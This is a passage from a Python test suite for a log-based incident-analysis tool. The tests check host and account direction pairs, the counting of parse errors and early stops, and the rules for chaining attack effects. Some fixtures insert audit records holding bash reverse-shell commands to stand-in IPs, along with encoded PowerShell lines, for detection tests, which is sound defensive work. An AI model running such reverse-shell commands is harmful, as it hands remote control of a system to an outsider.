        ed2.mkdir(parents=True)
        dbp2 = ed2 / "mapper.db"
        con2 = sqlite3.connect(dbp2)
        con2.executescript(mapper_store.SCHEMA)
        with con2:
            con2.execute("INSERT INTO pt VALUES (?, '', 6, ?, ?)", (run_id, float(b_cut - 3600), t_cut))
            for i, sg in enumerate(sigs_b):
                bp = b_cut - (6 - i) * 600
                con2.execute("INSERT INTO ent_bin VALUES (?, '', 'host', 'host-b.example', ?, 1)", (run_id, bp))
                con2.execute("INSERT INTO kind_bin VALUES (?, '', ?, ?, 1)", (run_id, sg, bp))
        con2.close()
        out2 = behaviour.build_behaviour_and_hypotheses(
            ed2, {}, {"steps": [], "context": [], "creds": []}, ev_m,
            {"episodes": [{"id": "E2", "t": t_cut, "t1": t_cut + 60.0, "key_entities": ["host-b.example"],
                           "hosts": ["host-b.example"], "kind_sigs": ["sig_A"], "source": "os · audit"}]},
        )
        row_b2 = next(r for r in out2["behaviour"] if r["entity_val"].lower() == "host-b.example")
        self.assertFalse(json.loads(row_b2["meta_json"]).get("novel_transition"),
                         "must NOT infer entity sequence from global kind_bin when ent_kind_bin is absent")
        cov_txt = (out2.get("status_line", "") + " " + " ".join(out2.get("coverage_notes") or ())).lower()
        self.assertIn("role and sequence order not fully measured", cov_txt,
                      f"missing per-entity sequence must report unmeasured coverage: {out2}")

    def test_31_1894n_canonical_role_direction_from_rawsink_and_unmeasured_source_coverage(self):
        """18.94 (4n + REPORT_VERSION 65):
          - RawSink derives dir_bin ONLY from canonical family role fields (src/dst host or IP, subject/target account),
            NEVER from Splunk's reporting host.
          - A host that was only a destination in prior canonical events becomes a source and is flagged.
          - A source without canonical role fields records NO dir_bin rows, makes NO role claim, and reports
            'role not measured' in coverage.
          - REPORT_VERSION >= 65 rejects stored v64."""
        from voyager import mapper_store
        from voyager.analyzers import incident
        from voyager.analyzers.incident import behaviour, temporal
        from app.services import workbench as wb

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        (ed / "seeds" / "01_srv02" / "raw" / "win__sec").mkdir(parents=True)
        (ed / "seeds" / "01_srv02" / "raw" / "app__worker").mkdir(parents=True)
        (ed / "case.json").write_text('{"seeds":[{"value":"srv02.example","slug":"01_srv02"}]}', encoding="utf-8")

        t_cut = 1700330000.0
        # 1. Ingest prior canonical Windows events where srv02.example is ONLY a destination (ComputerName=srv02.example,
        #    WorkstationName=wkstn01.example) while Splunk reporting host is collector01.example!
        win_dir = ed / "seeds" / "01_srv02" / "raw" / "win__sec"
        win_sink = mapper_store.RawSink(ed, win_dir, {"index": "win", "sourcetype": "XmlWinEventLog:Security"})
        try:
            win_sink.begin({"n": 1, "earliest": int(t_cut - 3600), "latest": int(t_cut)})
            win_rows = [
                {
                    "_time": t_cut - (4 - i) * 600.0,
                    "host": "collector01.example",
                    "index": "win",
                    "sourcetype": "XmlWinEventLog:Security",
                    "_raw": (
                        f"EventCode=4624 ComputerName=srv02.example WorkstationName=wkstn01.example "
                        f"TargetUserName=user_r TargetDomainName=CORP IpAddress=198.51.100.10 LogonType=3 seq={i}"
                    ),
                }
                for i in range(4)
            ]
            win_sink.rows(win_rows)
            win_sink.commit({"n": 1, "earliest": int(t_cut - 3600), "latest": int(t_cut)}, len(win_rows))
        finally:
            win_sink.close()

        # 2. Ingest prior App log events (NO canonical dst/src role fields!) with reporting host app01.example
        app_dir = ed / "seeds" / "01_srv02" / "raw" / "app__worker"
        app_sink = mapper_store.RawSink(ed, app_dir, {"index": "app", "sourcetype": "app:worker"})
        try:
            app_sink.begin({"n": 1, "earliest": int(t_cut - 3600), "latest": int(t_cut)})
            app_rows = [
                {
                    "_time": t_cut - (4 - i) * 600.0,
                    "host": "app01.example",
                    "index": "app",
                    "sourcetype": "app:worker",
                    "_raw": f"2026-12-15T10:0{i}:00Z INFO component=worker user=user_app message=srv02.example_batch_{i}",
                }
                for i in range(4)
            ]
            app_sink.rows(app_rows)
            app_sink.commit({"n": 1, "earliest": int(t_cut - 3600), "latest": int(t_cut)}, len(app_rows))
        finally:
            app_sink.close()

        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        dir_rows = con.execute("SELECT src, dst, role, run FROM dir_bin").fetchall()
        con.close()
        # Verify canonical src->dst recorded for win__sec, NEVER reporting host collector01.example or app01.example!
        self.assertTrue(any(s == "wkstn01.example" and d == "srv02.example" for s, d, _r, _run in dir_rows),
                        f"dir_bin must record canonical workstation -> computer: {dir_rows}")
        self.assertFalse(any("collector01.example" in (s, d) for s, d, _r, _run in dir_rows),
                         f"reporting host collector01.example must NOT be used as direction: {dir_rows}")
        self.assertFalse(any("app__worker" in run_v for _s, _d, _r, run_v in dir_rows),
                         f"source without canonical role fields must record ZERO dir_bin rows: {dir_rows}")

        # Now srv02.example acts as source toward dc01.example at t_cut -> MUST flag role_change!
        # And user_app -> app01.example (from app__worker with no role fields) -> NO role_change + 'role not measured'!
        ev_m = {
            "anchor_id": "N1",
            "observations": [
                {"obs_id": "N1", "kind": "logon", "subject_typ": "host", "subject_val": "srv02.example",
                 "target_typ": "host", "target_val": "dc01.example", "host": "dc01.example",
                 "source": "win · XmlWinEventLog:Security", "time_kind": "point", "t0": t_cut, "t1": t_cut,
                 "outcome": temporal.OUTCOME_EFFECT, "summary": "logon"},
                {"obs_id": "N2", "kind": "logon", "subject_typ": "account", "subject_val": "user_app",
                 "target_typ": "host", "target_val": "app01.example", "host": "app01.example",
                 "source": "app · app:worker", "time_kind": "point", "t0": t_cut, "t1": t_cut,
                 "outcome": temporal.OUTCOME_EFFECT, "summary": "batch"},
            ],
            "aliases": [], "links": [],
            "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
        }
        out = behaviour.build_behaviour_and_hypotheses(ed, {}, {"steps": [], "context": [], "creds": []}, ev_m, {})
        row_srv02 = next(r for r in out["behaviour"] if r["entity_val"].lower() == "srv02.example")
        row_app = next(r for r in out["behaviour"] if r["entity_val"].lower() == "user_app")
        self.assertTrue(json.loads(row_srv02["meta_json"]).get("role_change"),
                        f"destination-only host becoming canonical source MUST flag role_change: {row_srv02}")
        self.assertFalse(json.loads(row_app["meta_json"]).get("role_change"),
                         f"source without role fields must NOT claim role_change: {row_app}")
        cov_txt = (out.get("status_line", "") + " " + " ".join(out.get("coverage_notes") or ())).lower()
        self.assertIn("role not measured", cov_txt,
                      f"source without canonical role fields must report 'role not measured' in coverage: {out}")
        # Stage E: the verdict's status line stays short; what was not measured is told once, under Scope and limits
        self.assertNotIn("not measured", out["status_line"])
        self.assertNotIn("supporting context", out["status_line"])
        scope_txt = " ".join(v for _, v in incident.scope(
            {"behaviour": {"coverage_notes": out["coverage_notes"]}}, {"steps": [], "context": []}))
        self.assertIn("role not measured", scope_txt)

        # REPORT_VERSION >= 65 rejects stored v64
        self.assertGreaterEqual(incident.REPORT_VERSION, 65)
        tmp_v64 = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp_v64, True)
        inv_v64 = Path(tmp_v64) / "v64"
        ed_v64 = inv_v64 / "entities"
        ed_v64.mkdir(parents=True)
        published.path(ed_v64, "incident_report.html").write_text(
            '<!doctype html><meta name="voyager-report" content="64"><title>Old</title>' + (" " * 600) + "</html>",
            encoding="utf-8",
        )
        self.assertFalse(wb._report_is_valid_current(inv_v64, incident.REPORT_VERSION))

    def test_32_1895o_outbound_event_gives_single_src_to_dest_no_computer_or_domain(self):
        """18.95 (1o): An outbound event with src_ip, dest_ip, computer and domain MUST give
        EXACTLY ONE address pair (src -> dest) and NO pair to computer or domain.
        Account (subject->target) and mail (sender->recipient) pairs remain intact."""
        from voyager import mapper_store

        # 1. Direct canonical_directions check: no cross-product, no domain, no computer when dest_ip exists
        got_out = {
            "src_ip": "198.51.100.10",
            "client_ip": "198.51.100.11",
            "dest_ip": "203.0.113.50",
            "computer": "wkstn01.example",
            "host": "wkstn01.example",
            "domain": "CORP",
        }
        pairs = mapper_store.canonical_directions(got_out)
        addr_pairs = [p for p in pairs if p[2] == "src_to_dst"]
        self.assertEqual(
            addr_pairs, [("198.51.100.10", "203.0.113.50", "src_to_dst")],
            f"outbound event must give exactly one src->dest address pair (no computer, no domain, no cross-product): {pairs}",
        )

        # Account & mail pairs still emitted cleanly
        got_acct = {
            "src_ip": "198.51.100.10", "dest_ip": "203.0.113.50",
            "subject_account": "admin_a", "subject_domain": "CORP",
            "target_account": "user_b", "target_domain": "CORP",
            "sender": "alice@example", "recipient": "bob@example",
        }
        pairs_a = mapper_store.canonical_directions(got_acct)
        self.assertIn(("corp\\admin_a", "corp\\user_b", "subject_to_target"), pairs_a)
        self.assertIn(("alice@example", "bob@example", "sender_to_recipient"), pairs_a)
        self.assertEqual([p for p in pairs_a if p[2] == "src_to_dst"],
                         [("198.51.100.10", "203.0.113.50", "src_to_dst")])

        # 2. Real RawSink ingest of an outbound network event carrying domain=CORP and reporting host=wkstn01.example
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        raw_dir = ed / "seeds" / "01_o" / "raw" / "net__fw"
        raw_dir.mkdir(parents=True)
        (ed / "case.json").write_text('{"seeds":[{"value":"198.51.100.10","slug":"01_o"}]}', encoding="utf-8")
        sink = mapper_store.RawSink(ed, raw_dir, {"index": "net", "sourcetype": "fw:traffic"})
        try:
            t0 = 1700340000.0
            sink.begin({"n": 1, "earliest": int(t0 - 60), "latest": int(t0 + 60)})
            sink.rows([{
                "_time": t0,
                "host": "wkstn01.example",
                "index": "net",
                "sourcetype": "fw:traffic",
                "_raw": "src_ip=198.51.100.10 dest_ip=203.0.113.50 domain=CORP dst_port=443 proto=tcp action=allow bytes=512",
            }])
            sink.commit({"n": 1, "earliest": int(t0 - 60), "latest": int(t0 + 60)}, 1)
        finally:
            sink.close()

        con = sqlite3.connect(ed / "mapper.db")
        rows = con.execute("SELECT src, dst, role FROM dir_bin").fetchall()
        con.close()
        self.assertEqual(rows, [("198.51.100.10", "203.0.113.50", "src_to_dst")],
                         f"outbound RawSink event must store only src->dest, never domain or computer: {rows}")

    def test_33_1895p_inbound_logon_client_and_computer_only_gives_client_to_computer(self):
        """18.95 (1p): An inbound logon with a client address and computer only (no explicit dest)
        MUST give exactly one pair: client -> computer. A local event with computer only gives none."""
        from voyager import mapper_store

        # Direct canonical_directions check
        self.assertEqual(
            mapper_store.canonical_directions({"client_ip": "198.51.100.20", "computer": "srv01.example"}),
            [("198.51.100.20", "srv01.example", "src_to_dst")],
        )
        self.assertEqual(
            mapper_store.canonical_directions({"computer": "srv01.example", "target_account": "user_p"}),
            [],
        )

        # Real RawSink ingest of an inbound Windows 4624 logon (src_ip + computer, no explicit dest)
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        raw_dir = ed / "seeds" / "01_p" / "raw" / "win__sec"
        raw_dir.mkdir(parents=True)
        (ed / "case.json").write_text('{"seeds":[{"value":"srv01.example","slug":"01_p"}]}', encoding="utf-8")
        sink = mapper_store.RawSink(ed, raw_dir, {"index": "win", "sourcetype": "XmlWinEventLog:Security"})
        try:
            t0 = 1700345000.0
            sink.begin({"n": 1, "earliest": int(t0 - 60), "latest": int(t0 + 60)})
            sink.rows([{
                "_time": t0,
                "host": "collector02.example",
                "index": "win",
                "sourcetype": "XmlWinEventLog:Security",
                "_raw": "EventCode=4624 ComputerName=srv01.example IpAddress=198.51.100.20 TargetUserName=user_p LogonType=3",
            }])
            sink.commit({"n": 1, "earliest": int(t0 - 60), "latest": int(t0 + 60)}, 1)
        finally:
            sink.close()

        con = sqlite3.connect(ed / "mapper.db")
        rows = con.execute("SELECT src, dst, role FROM dir_bin").fetchall()
        con.close()
        self.assertEqual(rows, [("198.51.100.20", "srv01.example", "src_to_dst")],
                         f"inbound logon must store exactly client_ip -> computer: {rows}")

    def test_34_1895q_malformed_event_counted_and_per_tag_early_stop_reported_v66(self):
        """18.95 (2q + Scope + REPORT_VERSION 66):
          - A malformed event (or parser error) inside a source with role fields is counted in dir_stats
            and reported in coverage (never silently swallowed).
          - Early stop is per (run, tag), NOT per run; its named threshold is listed in Scope;
            a tag that hits early stop is reported as stopped early (never silently treated as 'no role fields').
          - REPORT_VERSION >= 66 rejects stored v65."""
        from voyager import mapper_store
        from voyager.analyzers import incident
        from voyager.analyzers.incident import behaviour, temporal
        from app.services import workbench as wb

        # 1. Named early-stop threshold must exist and be listed in Scope
        self.assertTrue(hasattr(mapper_store, "ROLE_PROBE_EARLY_STOP_MISSES"),
                        "early-stop threshold must have a named label ROLE_PROBE_EARLY_STOP_MISSES")
        early_n = int(mapper_store.ROLE_PROBE_EARLY_STOP_MISSES)
        scope_items = incident.scope({"period": [1700350000.0, 1700360000.0], "series": {}}, {"steps": [], "context": [], "creds": []})
        scope_txt = " ".join(f"{k} {v}" for k, v in scope_items).lower()
        self.assertIn(str(early_n), scope_txt, f"Scope must list ROLE_PROBE_EARLY_STOP_MISSES ({early_n}): {scope_items}")
        self.assertIn("early", scope_txt)

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        win_dir = ed / "seeds" / "01_a" / "raw" / "win__sec"
        grp_dir = ed / "groups" / "g01_ab" / "raw" / "mix__log"
        win_dir.mkdir(parents=True)
        grp_dir.mkdir(parents=True)
        case_obj = {
            "seeds": [
                {"value": "srv01.example", "slug": "01_a", "group": "g01_ab", "gi": 0},
                {"value": "srv02.example", "slug": "02_b", "group": "g01_ab", "gi": 1},
            ]
        }
        (ed / "case.json").write_text(json.dumps(case_obj), encoding="utf-8")

        t_cut = 1700355000.0
        # 2. Source WITH role fields containing 2 valid events + 2 malformed events (broken JSON & broken XML)
        ws = mapper_store.RawSink(ed, win_dir, {"index": "win", "sourcetype": "XmlWinEventLog:Security"}, case=case_obj)
        try:
            ws.begin({"n": 1, "earliest": int(t_cut - 3600), "latest": int(t_cut)})
            w_rows = [
                {"_time": t_cut - 1800.0, "host": "col01.example", "index": "win", "sourcetype": "XmlWinEventLog:Security",
                 "_raw": "EventCode=4624 ComputerName=srv01.example IpAddress=198.51.100.31 TargetUserName=user_q LogonType=3 seq=1"},
                {"_time": t_cut - 1500.0, "host": "col01.example", "index": "win", "sourcetype": "XmlWinEventLog:Security",
                 "_raw": '{"EventCode": 4624, "ComputerName": "srv01.example", "broken_truncated'},
                {"_time": t_cut - 1200.0, "host": "col01.example", "index": "win", "sourcetype": "XmlWinEventLog:Security",
                 "_raw": "<Event><System><EventID>4624</EventID><Computer>srv01.example"},
                {"_time": t_cut - 900.0, "host": "col01.example", "index": "win", "sourcetype": "XmlWinEventLog:Security",
                 "_raw": "EventCode=4624 ComputerName=srv01.example IpAddress=198.51.100.31 TargetUserName=user_q LogonType=3 seq=2"},
            ]
            ws.rows(w_rows)
            ws.commit({"n": 1, "earliest": int(t_cut - 3600), "latest": int(t_cut)}, len(w_rows))
        finally:
            ws.close()

        # 3. Group pull with TWO tags in the SAME run:
        #    - tag "0" gets early_n + 10 unrecognised plain lines -> hits early stop for tag "0"
        #    - tag "1" gets 3 valid Windows events AFTER tag "0" stopped -> tag "1" MUST STILL be measured!
        gs = mapper_store.RawSink(ed, grp_dir, {"index": "mix", "sourcetype": "mix:log", "seeds": [0, 1]}, case=case_obj)
        try:
            gs.begin({"n": 1, "earliest": int(t_cut - 3600), "latest": int(t_cut)})
            g_rows = [
                {"_time": t_cut - 3000.0 + i * 10.0, "host": "mix01.example", "index": "mix", "sourcetype": "mix:log",
                 "voyager_seeds": "0", "_raw": f"opaque unstructured telemetry blob #{i} for srv01.example"}
                for i in range(early_n + 10)
            ] + [
                {"_time": t_cut - 600.0 + j * 60.0, "host": "col02.example", "index": "mix", "sourcetype": "mix:log",
                 "voyager_seeds": "1",
                 "_raw": f"EventCode=4624 ComputerName=srv02.example IpAddress=198.51.100.32 TargetUserName=user_q2 LogonType=3 seq={j}"}
                for j in range(3)
            ]
            gs.rows(g_rows)
            gs.commit({"n": 1, "earliest": int(t_cut - 3600), "latest": int(t_cut)}, len(g_rows))
        finally:
            gs.close()

        con = sqlite3.connect(ed / "mapper.db")
        stats_rows = {
            (r, tg): (m, nr, pe, se, sk)
            for r, tg, m, nr, pe, se, sk in con.execute(
                "SELECT run, tag, measured, no_role, parse_errors, stopped_early, skipped_after_stop FROM dir_stats"
            )
        }
        grp_tag1_dirs = con.execute(
            "SELECT src, dst FROM dir_bin WHERE run = 'groups/g01_ab/raw/mix__log' AND tag = '1'"
        ).fetchall()
        con.close()

        # Verify win__sec counted 2 measured and 2 parse_errors (NOT swallowed!)
        w_st = stats_rows.get(("seeds/01_a/raw/win__sec", ""))
        self.assertIsNotNone(w_st, f"dir_stats must record win__sec: {stats_rows}")
        self.assertEqual(w_st[0], 2, f"win__sec must count 2 measured events: {w_st}")
        self.assertEqual(w_st[2], 2, f"win__sec must count 2 malformed parse_errors: {w_st}")

        # Verify group run stopped early on tag "0" ONLY, while tag "1" was still measured!
        g0 = stats_rows.get(("groups/g01_ab/raw/mix__log", "0"))
        g1 = stats_rows.get(("groups/g01_ab/raw/mix__log", "1"))
        self.assertIsNotNone(g0)
        self.assertEqual(g0[3], 1, f"tag '0' must be marked stopped_early=1: {g0}")
        self.assertEqual(g0[4], 10, f"tag '0' must count 10 skipped_after_stop: {g0}")
        self.assertIsNotNone(g1)
        self.assertEqual(g1[0], 3, f"tag '1' must still be measured (early stop is per tag, not per run): {g1}")
        self.assertEqual(g1[3], 0, f"tag '1' must NOT be stopped early: {g1}")
        self.assertTrue(grp_tag1_dirs, "tag '1' must have dir_bin rows even after tag '0' stopped early")

        # Verify coverage surfaces BOTH the malformed read failures AND the early stop!
        ev_m = {
            "anchor_id": "Q1",
            "observations": [
                {"obs_id": "Q1", "kind": "logon", "subject_typ": "host", "subject_val": "srv01.example",
                 "target_typ": "host", "target_val": "dc01.example", "host": "dc01.example",
                 "source": "win · XmlWinEventLog:Security", "time_kind": "point", "t0": t_cut, "t1": t_cut,
                 "outcome": temporal.OUTCOME_EFFECT, "summary": "logon"},
            ],
            "aliases": [], "links": [],
            "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
        }
        out = behaviour.build_behaviour_and_hypotheses(ed, {}, {"steps": [], "context": [], "creds": []}, ev_m, {})
        cov_txt = (out.get("status_line", "") + " " + " ".join(out.get("coverage_notes") or ())).lower()
        self.assertIn("role not measured across all sources", cov_txt,
                      f"malformed events and early-stopped tag must be reported in coverage: {out}")

        # REPORT_VERSION >= 66 rejects stored v65
        self.assertGreaterEqual(incident.REPORT_VERSION, 66)
        tmp_v65 = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp_v65, True)
        inv_v65 = Path(tmp_v65) / "v65"
        ed_v65 = inv_v65 / "entities"
        ed_v65.mkdir(parents=True)
        published.path(ed_v65, "incident_report.html").write_text(
            '<!doctype html><meta name="voyager-report" content="65"><title>Old</title>' + (" " * 600) + "</html>",
            encoding="utf-8",
        )
        self.assertFalse(wb._report_is_valid_current(inv_v65, incident.REPORT_VERSION))

    def test_35_1896r_rejected_stage_c_hop_keeps_effects_separate_and_unrelated(self):
        """18.96 (r): Two effects across two sourcetypes connected only by a hop that Stage C rejects
        (ambiguous clock overlap OR revoked across a password reset) MUST stay separate chains,
        never Confirmed/strong, with the second surfaced as unrelated."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "rej_hop"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"rej_hop","name":"Rejected Hop"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\actor_r"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700360000.0
        # Cross-source clock overlap: os1/audit at t0 and win/sysmon at t0 + 10s (within 30s+30s cross-source skew -> ambiguous!)
        # AND same account CORP\actor_r on both, sharing host srv01.example so Stage C emits a link that hop_status rejects as 'ambiguous'!
        with con:
            con.execute("INSERT INTO anom_run VALUES (?, 'os1', 'audit')", ("seeds/01_r/raw/os1__audit",))
            con.execute("INSERT INTO anom_run VALUES (?, 'win', 'sysmon')", ("seeds/01_r/raw/win__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"rej_1", "seeds/01_r/raw/os1__audit", t0, "os1", "audit", "srv01.example", "win.encoded_ps",
                 'EventCode=1 User=CORP\\actor_r Computer=srv01.example Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"rej_2", "seeds/01_r/raw/win__sysmon", t0 + 10.0, "win", "sysmon", "srv01.example", "win.encoded_ps",
                 'EventCode=1 User=CORP\\actor_r Computer=srv01.example Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_r/raw/os1__audit", t0, t0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_r/raw/win__sysmon", t0 + 10.0, t0 + 10.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Rejected Hop")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        self.assertEqual(lead.get("independent_sources"), 1,
                         f"ambiguous cross-source hop rejected by Stage C must NOT merge into 2 sources: {lead}")
        self.assertNotEqual(lead.get("confidence"), "strong",
                            f"rejected-hop single-source chain must NOT be strong: {lead}")
        self.assertFalse(str(lead.get("title") or "").lower().startswith("confirmed"),
                         f"rejected-hop chain must NOT be Confirmed: {lead}")
        unrelated = beh.get("unrelated") or []
        self.assertGreaterEqual(len(unrelated), 1, f"second effect after rejected hop must appear as unrelated: {beh}")
        ro = behaviour.read_behaviour_ro(dbp)
        unrel_exps = [e for e in ro["explanations"] if e["kind"] == "unrelated"]
        self.assertGreaterEqual(len(unrel_exps), 1)

    def test_36_1896s_shared_host_with_unknown_time_never_merges(self):
        """18.96 (s): Two effects sharing a host across two sourcetypes, with unknown time on one,
        MUST NOT merge into one chain."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "unk_time"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"unk_time","name":"Unknown Time"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"srv01.example"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700365000.0
        with con:
            con.execute("INSERT INTO anom_run VALUES (?, 'os1', 'audit')", ("seeds/01_s/raw/os1__audit",))
            con.execute("INSERT INTO anom_run VALUES (?, 'win', 'sysmon')", ("seeds/01_s/raw/win__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"unk_1", "seeds/01_s/raw/os1__audit", t0, "os1", "audit", "srv01.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.71/4441 0>&1"'),
            )
            # Second effect on the SAME host srv01.example from another sourcetype with UNKNOWN timestamp (t = NULL)!
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"unk_2", "seeds/01_s/raw/win__sysmon", None, "win", "sysmon", "srv01.example", "win.encoded_ps",
                 'EventCode=1 Computer=srv01.example Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_s/raw/os1__audit", t0, t0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Unknown Time")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        self.assertEqual(lead.get("independent_sources"), 1,
                         f"shared host with unknown time on one effect must NOT merge into 2 sources: {lead}")
        self.assertNotEqual(lead.get("confidence"), "strong")
        self.assertFalse(str(lead.get("title") or "").lower().startswith("confirmed"))
        unrelated = beh.get("unrelated") or []
        self.assertGreaterEqual(len(unrelated), 1, f"untimed second effect must stay separate as unrelated: {beh}")

    def test_37_1896t_future_hub_compromise_never_merges_earlier_effects(self):
        """18.96 (t): A hub compromised ONLY AFTER two earlier independent effects that touch it
        MUST NOT merge those earlier effects into one chain; and `temporal.hop_status` enforces
        `t_comp <= u_t` (rejecting hops before the hub's compromise, accepting only at or after)."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import temporal, workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "fut_hub"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"fut_hub","name":"Future Hub"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"198.51.100.72"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700370000.0
        b0 = int(t0 // 60) * 60
        hub_ip = "198.51.100.72"
        with con:
            # Shared hub has 10 distinct prior neighbours (>= HUB_MIN_PRIOR_NEIGHBOURS = 8) strictly before t0
            for i in range(10):
                con.execute(
                    "INSERT INTO co_bin VALUES (?, ?, 'seeds/01_h/raw/net__hub', '', ?, 5)",
                    (hub_ip, f"peer{i:02d}.example", b0 - 3600 + i * 60),
                )
            con.execute("INSERT INTO anom_run VALUES (?, 'os1', 'audit')", ("seeds/01_h/raw/os1__audit",))
            con.execute("INSERT INTO anom_run VALUES (?, 'os2', 'sysmon')", ("seeds/01_h/raw/os2__sysmon",))
            con.execute("INSERT INTO anom_run VALUES (?, 'os3', 'edr')", ("seeds/01_h/raw/os3__edr",))
            # Two EARLIER independent effects on separate hosts touching the shared hub (NOT compromising the hub!)
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"fh_1", "seeds/01_h/raw/os1__audit", t0, "os1", "audit", "srv01.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/{hub_ip}/4441 0>&1"'),
            )
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"fh_2", "seeds/01_h/raw/os2__sysmon", t0 + 180.0, "os2", "sysmon", "srv02.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0 + 180.0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/{hub_ip}/4442 0>&1"'),
            )
            # Hub ITSELF is compromised ONLY LATER at t0 + 3600 (1 hour AFTER both earlier effects!)
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"fh_later", "seeds/01_h/raw/os3__edr", t0 + 3600.0, "os3", "edr", hub_ip, "unix.revshell",
                 f'type=EXECVE msg=audit({t0 + 3600.0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.73/4444 0>&1"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_h/raw/os1__audit", t0, t0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_h/raw/os2__sysmon", t0 + 180.0, t0 + 180.0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_h/raw/os3__edr", t0 + 3600.0, t0 + 3600.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Future Hub")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        # Earlier effects (t0, t0+180) MUST NOT merge via a hub compromised only later at t0+3600!
        self.assertEqual(lead.get("independent_sources"), 1,
                         f"future hub compromise at t0+3600 must NOT merge earlier independent effects: {beh}")
        self.assertNotEqual(lead.get("confidence"), "strong")
        self.assertFalse(str(lead.get("title") or "").lower().startswith("confirmed"))
        unrelated = beh.get("unrelated") or []
        self.assertGreaterEqual(len(unrelated), 2,
                                f"all 3 independent chains (2 earlier + 1 later) must stay separate: {beh}")

        # Direct verification of temporal hub guard (`t_comp <= u_t`) in shared `temporal.hop_status`:
        obs_h = [
            {"obs_id": "H_A1", "kind": "logon", "subject_typ": "account", "subject_val": "CORP\\actor_x",
